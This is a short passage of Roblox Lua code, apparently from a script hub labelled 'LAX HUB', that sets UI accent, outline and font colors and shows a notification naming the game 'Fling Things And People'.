	if t2.value7.AccentColor then
		t2.value7.AccentColor:SetValueRGB(Color3.fromRGB(255, 255, 255))
	end

	if t2.value7.OutlineColor then
		t2.value7.OutlineColor:SetValueRGB(Color3.fromRGB(40, 40, 40))
	end

	if not t2.value7.FontColor then
		t2.value1:SetFont(Enum.Font.Fantasy)

		return
	end

	t2.value7.FontColor:SetValueRGB(Color3.fromRGB(255, 255, 255))
	t2.value1:SetFont(Enum.Font.Fantasy)
end)
t2.value1:Notify({
	Title = "Fling Things And People",
	Description = "LAX HUB",
	Time = 3
})
